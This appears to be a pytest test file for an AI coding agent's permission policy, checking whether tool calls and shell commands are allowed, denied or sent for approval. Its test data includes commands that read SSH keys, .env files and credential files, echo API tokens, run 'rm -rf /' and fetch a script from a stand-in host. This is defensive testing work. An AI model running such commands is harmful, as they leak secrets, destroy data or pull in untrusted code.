from __future__ import annotations

from pathlib import Path

import pytest

from crew.agents.policy import Policy, Tier, describe

WS = Path("C:/Users/me/crew-workspaces/demo")
WT = Path("C:/Users/me/.crew/worktrees/J1/J1-01")


@pytest.fixture
def policy() -> Policy:
    return Policy(
        network_allowlist=["pypi.org", "docs.python.org", "github.com"],
        protected_dirs=[Path("C:/Users/me/.crew")],
        exempt_dirs=[Path("C:/Users/me/.crew/worktrees")],
    )


def tier(policy: Policy, tool: str, **inp: object) -> Tier:
    return policy.classify(tool, dict(inp), cwd=WT, write_roots=[WT], read_roots=[WS]).tier


@pytest.mark.parametrize(
    ("tool", "inp", "expected"),
    [
        ("Read", {"file_path": "src/app.py"}, Tier.ALLOW),
        ("Read", {"file_path": str(WS / "README.md")}, Tier.ALLOW),
        ("Read", {"file_path": "C:\\Users\\me\\Documents\\notes.txt"}, Tier.ASK),
        ("Read", {"file_path": ".env"}, Tier.DENY),
        ("Read", {"file_path": "config/.env.production"}, Tier.DENY),
        ("Read", {"file_path": ".env.example"}, Tier.ALLOW),
        ("Read", {"file_path": "C:/Users/me/.ssh/id_ed25519"}, Tier.DENY),
        ("Read", {"file_path": "C:/Users/me/.claude/.credentials.json"}, Tier.DENY),
        ("Glob", {"pattern": "**/*.py"}, Tier.ALLOW),
        ("Write", {"file_path": "src\\csv2json\\cli.py"}, Tier.ALLOW),
        ("Edit", {"file_path": str(WT / "tests" / "test_cli.py")}, Tier.ALLOW),
        ("Edit", {"file_path": "../../../../Desktop/x.txt"}, Tier.ASK),
        ("Write", {"file_path": str(WS / "main.py")}, Tier.ASK),  # the real workspace
        ("Write", {"file_path": "C:\\Windows\\System32\\drivers\\etc\\hosts"}, Tier.DENY),
        ("Write", {"file_path": "server.key"}, Tier.DENY),
        ("WebSearch", {"query": "python csv module"}, Tier.ALLOW),
        ("WebFetch", {"url": "https://docs.python.org/3/library/csv.html"}, Tier.ALLOW),
        ("WebFetch", {"url": "https://example.com/data"}, Tier.ASK),
        ("TodoWrite", {"todos": []}, Tier.ALLOW),
        ("mcp__other__thing", {}, Tier.ASK),
    ],
)
def test_file_and_web_tools(
    policy: Policy, tool: str, inp: dict[str, object], expected: Tier
) -> None:
    assert tier(policy, tool, **inp) == expected


@pytest.mark.parametrize(
    ("cmd", "expected"),
    [
        ("pytest -q", Tier.ALLOW),
        ("uv run pytest tests/", Tier.ALLOW),
        ("python -m pip install -e .", Tier.ALLOW),
        ("pip install requests", Tier.ALLOW),
        ("ruff check . && mypy src", Tier.ALLOW),
        ("git add -A && git commit -m 'feat: x'", Tier.ALLOW),
        ("git status", Tier.ALLOW),
        ("ls -la", Tier.ALLOW),
        ("C:/Python312/python.exe -m pytest", Tier.ALLOW),
        ("curl https://pypi.org/simple/requests/", Tier.ALLOW),
        # approval tier
        ("git push origin main", Tier.ASK),
        ("rm build/output.json", Tier.ASK),
        ("Remove-Item old.txt", Tier.ASK),
        ("npm install -g typescript", Tier.ASK),
        ("uv tool install ruff", Tier.ASK),
        ("winget install foo", Tier.ASK),
        ("curl https://example.com/api", Tier.ASK),
        ("wget http://evil.test/x.sh", Tier.ASK),
        ("cat C:/Users/me/Documents/budget.xlsx", Tier.ASK),
        ("cd ../../.. && ls", Tier.ASK),
        ("aws s3 ls", Tier.ASK),
        ("npm publish", Tier.ASK),
        ("gh pr create --fill", Tier.ASK),
        ("git reset --hard HEAD~3", Tier.ASK),
        # hard deny
        ("cat .env", Tier.DENY),
        ("type config\\.env.local", Tier.DENY),
        ("echo $ANTHROPIC_API_KEY", Tier.DENY),
        ("echo $env:GITHUB_TOKEN", Tier.DENY),
        ("printenv", Tier.DENY),
        ("Get-ChildItem env:", Tier.DENY),
        ("cat ~/.ssh/id_rsa", Tier.DENY),
        ("shutdown /s /t 0", Tier.DENY),
        ("reg add HKLM\\Software\\X /v y", Tier.DENY),
        ("sudo rm -rf /var", Tier.DENY),
        ("rm -rf /", Tier.DENY),
        ("rm -rf ~", Tier.DENY),
        ("Set-ExecutionPolicy Unrestricted", Tier.DENY),
        ("echo hi > C:/Windows/System32/x.dll", Tier.DENY),
        ("type %USERPROFILE%\\.claude\\.credentials.json", Tier.DENY),
    ],
)
def test_shell_commands(policy: Policy, cmd: str, expected: Tier) -> None:
    assert tier(policy, "Bash", command=cmd) == expected, cmd


def test_env_example_is_not_a_secret(policy: Policy) -> None:
    assert tier(policy, "Bash", command="cp .env.example .env.sample") == Tier.ALLOW


def test_git_bash_paths_are_normalized(policy: Policy) -> None:
    inside = "/c/Users/me/.crew/worktrees/J1/J1-01/src/x.py"
    assert tier(policy, "Bash", command=f"cat {inside}") == Tier.ALLOW
    assert tier(policy, "Bash", command="cat /c/Users/me/.crew/state.db") == Tier.DENY
    assert tier(policy, "Read", file_path=r"C:\Users\me\.crew\daemon.json") == Tier.DENY
    assert tier(policy, "Bash", command="cat /c/Users/me/Documents/x.txt") == Tier.ASK


def test_labels() -> None:
    assert describe("Edit", {"file_path": str(WT / "src" / "api.py")}, WT) == "Edit src/api.py"
    assert describe("Bash", {"command": "pytest  -q"}) == "Bash: pytest -q"
    assert describe("mcp__crew__propose_plan", {}) == "propose_plan"


def test_approval_detail_is_full_command() -> None:
    from crew.daemon.approvals import full_detail

    cmd = "cd /x && grep -n '^def test_' tests/test_cli.py && rm -rf .verify-venv"
    assert full_detail("Bash", {"command": cmd}) == f"Bash: {cmd}"
    assert full_detail("Write", {"file_path": "C:/a.txt", "content": "x"}) == "Write: C:/a.txt"
